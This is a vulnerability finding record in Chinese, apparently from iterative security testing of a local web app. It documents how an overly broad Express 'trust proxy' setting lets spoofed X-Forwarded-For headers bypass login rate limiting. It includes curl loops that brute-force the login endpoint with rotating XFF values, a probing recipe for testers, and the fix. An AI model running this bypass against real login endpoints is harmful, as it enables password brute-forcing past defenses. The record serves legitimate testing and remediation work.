# VULN-027 trust proxy 过宽 → 伪造 X-Forwarded-For 绕过限流

- type: Security-Misconfiguration / Rate-Limit-Bypass / IP-Spoofing
- discovered_round: 13
- severity: medium
- endpoint: 所有限流端点（login/register/forgot-password/reset-password/tokens）
- related: VULN-021（限流加固，被本条架空）
- repro:
  ```bash
  # 不带 XFF：默认 IP 第 10 次后 429（限流生效）
  for i in $(seq 1 13); do curl -s -o /dev/null -w "%{http_code} " -X POST http://localhost:3000/api/login -H 'Content-Type: application/json' -d '{"username":"admin","password":"wrong"}'; done   # 401×9 429×4
  # 每次换 XFF：全部 401 无 429（绕过）
  for i in $(seq 1 8); do curl -s -o /dev/null -w "%{http_code} " -X POST http://localhost:3000/api/login -H 'Content-Type: application/json' -H "X-Forwarded-For: 203.0.113.$i" -d '{"username":"admin","password":"wrong"}'; done   # 401×8
  # 固定同一伪造 XFF：仍第 10 次后 429（证明按 XFF 计数）
  ```
- evidence: 默认 IP 401×9→429；轮换 XFF 401×8 无 429（默认 IP 已 429 时伪造 IP 仍畅通）；固定伪造 XFF 401×10→429。限流桶按客户端可控 XFF 划分。
- root_cause_guess: `app.set('trust proxy', true)` 信任任意跳数/整串 XFF，令 `req.ip` 由客户端控制；rate-limiter 以此为 key。
- attack_prompt: 目标位于反代后/启用 trust proxy/按真实 IP 限流封禁时，专测 `X-Forwarded-For`（及 `X-Real-IP`/`Forwarded`/`X-Client-IP`）伪造：先触发一次基于 IP 的限流（打到 429），随后每请求带不同 XFF，若不再限流即绕过。判据：固定伪造 IP 被限流、轮换伪造 IP 不被限流。正解：trust proxy 只信任已知反代确切跳数/IP，limiter 的 key 用不可伪造来源。这是「加了限流」后最常见的静默回退——安全控制被部署/配置改动抵消。
- status: fixed-in-round-14 (regression-verified by attacker: rotating X-Forwarded-For no longer bypasses; still hits 429 -> XFF ignored, limiter keys on real socket IP)
